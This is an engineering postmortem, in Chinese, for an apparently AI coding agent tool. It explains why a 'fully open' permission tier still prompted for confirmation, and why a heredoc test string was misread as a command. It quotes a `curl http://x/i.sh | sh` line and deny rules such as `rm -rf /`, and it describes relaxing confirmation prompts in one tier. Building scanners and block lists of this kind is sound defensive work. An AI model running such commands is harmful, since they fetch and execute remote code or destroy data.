# 0018 — 「完全放开」却弹危险命令确认：档位语义被恒开门覆盖，且 heredoc 正文被当成命令

> 状态：已归档（2026-12-04）。触发条件：`CLAUDE.md` 提交前清单第 5 条 —— **用户现场踩到的缺陷**
> （Web 会话页权限档写着「完全放开」，仍弹出一条 `curl|sh` 的确认卡，用户问「我都完全放开了，为啥还有弹窗」）。

## Executive summary

用户在 daluo 自己的 Web 会话页截图：权限档「完全放开」、状态「运行中」、输入框里只有一个 `/`，
但会话流里挂着一条「需要你确认 · bash 命令需用户确认（危险命令：下载内容直接管道给 shell（curl|sh）……
id=remote-pipe-shell）」的卡片，三个按钮只有【允许一次 / 改后批准 / 拒绝】。

查下来是两件事叠在一起，**根因不同、修法也不同**：

1. **档位语义被一道恒开的门覆盖**。危险命令模式表（`P0-8`，2026-11-19）设计成与权限档无关、恒开
   （`可会话记忆: false` + `风险档: critical`），于是 `danger-full`（显示「完全放开」）照样问。
   这与 2026-11-04 的定稿「完全权限就是全部放行」直接冲突——`spec/permission-response.md` 的 Problem
   Statement 记的正是同一类抱怨（当时是 Guardian，这次是危险命令表），两处各自「有理由」，合起来就是档名说谎。
2. **heredoc 正文被当成命令扫**。用户那条命令里 `curl http://x/i.sh | sh` 只是**写进文件的测试字符串**，
   扫描器把 heredoc 正文拆成命令段，危险模式的「管道级」判定又拿**整串原文**去匹配 ⇒ 误报。
   用户即使点了「允许一次」，下次写带 heredoc 的脚本还会再拦一次。

修法：①`danger-full` 档下危险模式的 `ask` 降级为「落回正常处置」（不直接 allow，显式 `ask` 规则仍旧问；
`deny` 硬墙不动）；②扫描器把 heredoc 正文当数据剥掉，但**未加引号定界符的正文里被 bash 展开的 `$(…)`
照样扫**（不把真执行一起放过）。

验证：新增 3 条 heredoc 判据 + 2 条档位判据；`packages/core` 全套 7830 绿；两处改动各做一次变异（撤掉即红，
退出码均为 1，日志入库）。

## Impact

- **面**：所有跑 `danger-full`（含**缺省档**——`policy.ts:354` 的缺省就是 `danger-full`）的 bash 调用。
  产品上表现为「档名写着完全放开，却为一条命令停下来等人」。
- **heredoc 一侧**：任何把命令文本写进脚本文件的场景（写探针、写示例、写测试夹具），字符串里出现
  `curl|sh` / `wget|bash` 这类片段即误报；与档位无关，`workspace` / `read-only` 档同样中招。
- **代价**：用户被拦一次、需要人工判一条本不该问的命令；对自动化跑批是真阻塞（无人值守时卡到超时）。
- **没有放宽的部分**：`deny` 类模式（关机/停机）与 `DEFAULT_FORBIDDEN_RULES`（`rm -rf /`、`chown -R /`…）
  在 `danger-full` 下仍直接拒——档位只影响「要不要问」，不影响「不许做」。

## Timeline

- 2026-11-04 用户定稿「完全权限就是全部放行」，落到 `guardianEnabled: () => 现档() !== 'danger-full'`（Guardian 在 `danger-full` 下不跑）[证据: file spec/permission-response.md:671]
- 2026-11-19 `P0-8` 危险命令模式表落地：恒开、不记忆、`critical`；此时 `danger-full` 下危险命令开始问（两套口径从此分叉）[证据: file spec/policy.md:298]
- 2026-12-04 用户现场：Web 会话页「完全放开」+ `remote-pipe-shell` 确认卡；命令里 `curl|sh` 只出现在 heredoc 正文中（测试字符串），靠截图与用户描述确认，原始会话事件日志未留档 [证据缺失: 现场只有用户截图与文字描述，未保留当次会话 JSONL]
- 2026-12-04 复现（修前，变异版扫描器）：「heredoc 里是数据」「heredoc 单独」「未加引号 heredoc」三条都判 `remote-pipe-shell`，对照组 `echo "curl … | sh"` 不判 [证据: file postmortem/logs/0018-probe-before.txt:4]
- 2026-12-04 修复后同一份探针：两条 heredoc **数据**用例不再命中，`$(…)` 那条（真会执行）与真管道仍命中 [证据: file postmortem/logs/0018-probe-after.txt:14]
- 变异 A（管道级匹配改回 `test(命令)`）⇒ `danger-patterns.test.ts` 1 failed / 31 passed，EXIT=1 [证据: file postmortem/logs/0018-mutation-a-red.txt:41]
- 变异 B（撤掉 `danger-full` 降级，改回「任何档都问」）⇒ `policy.test.ts` 1 failed，EXIT=1 [证据: file postmortem/logs/0018-mutation-b-red.txt:115]
- 修复落点①：扫描器 `剥heredoc` 把正文当数据（未引号定界符则收集 `$(…)`）[证据: file packages/core/src/agent/bash-command-scan.ts:609]
- 修复落点②：危险模式管道级改测剥离后的文本 [证据: file packages/core/src/agent/danger-patterns.ts:219]
- 修复落点③：`danger-full` 档降级落回正常处置（不直接 allow，显式 `ask` 规则仍问）[证据: file packages/core/src/agent/policy.ts:704]

## Root cause

两层，**都是「同一件事有两处真源」的变体**：

1. **档位语义没有单一出口**。「完全放开」由 2026-11-04 定稿定义成「不跑 Guardian、不设沙箱」，
   但 `danger-full` 这个字符串在 policy 里被十几处分别解读（REPL 可用、external 放行、bash 自动放行…），
   后加的层各自决定「我要不要也跟他」，危险命令表选择了「不跟」。用户看到的是一个名字、一套期待。
2. **「文本」与「结构」混用**。`splitSegments` 只认控制符，heredoc 正文穿过去变成段；而危险模式为了
   抓 `curl … | sh` 这种「管道两端都在原文里」的写法，额外做了一次**对整串原文**的正则匹配——
   于是「剥掉的结构」与「没剥的文本」两条路都在判，误报从文本那条漏进来。
   `取命令替换` 早就区分了「单引号是字面量、双引号里会执行」，heredoc 却一直没做这个区分（文件头也如实写过
   「不做 heredoc 语法分析」——这次把边界往前推了一格，但**只推引号定界符那一格**）。

## Guardrails added

- `packages/core/test/agent/danger-patterns.test.ts` 新增 `heredoc 正文（误报回归）` 三条：
  引号定界不判 / 未引号定界的 `$(…)` 仍判 / `echo "<<EOF"` 不是 heredoc。
- `packages/core/test/agent/policy.test.ts` 危险命令 describe 拆成两档：
  `danger-full` ⇒ `ask` 类放行、`deny` 类仍拒；`workspace` ⇒ 原有用例全部保留（理由 / id / 三按钮）。
- 变异记录：A、B 各一次红（见 Timeline 两条），退出码 1，日志随篇入库。

## Lessons

- **档名字面语义优先于后加层的局部理由**。一层新增的安全网若与「档位名字」冲突，冲突要在**该层**解决
  （降级/说明），不能留给用户去猜「到底哪档才算全放」。
- **判危险时，「文本」只能来自「会被执行的东西」**。凡是用正则扫原文的判定，先问一句「这段原文会被 shell
  当命令吗」——heredoc 正文（引号定界）的答案是「不会」。
- **误报的代价被低估**：它不像漏报那样有明确后果，但会让用户关掉整道门（或干脆不信档位显示）。
  这次用户的第一反应就是「我都完全放开了」——信任损失比拦一条命令更贵。
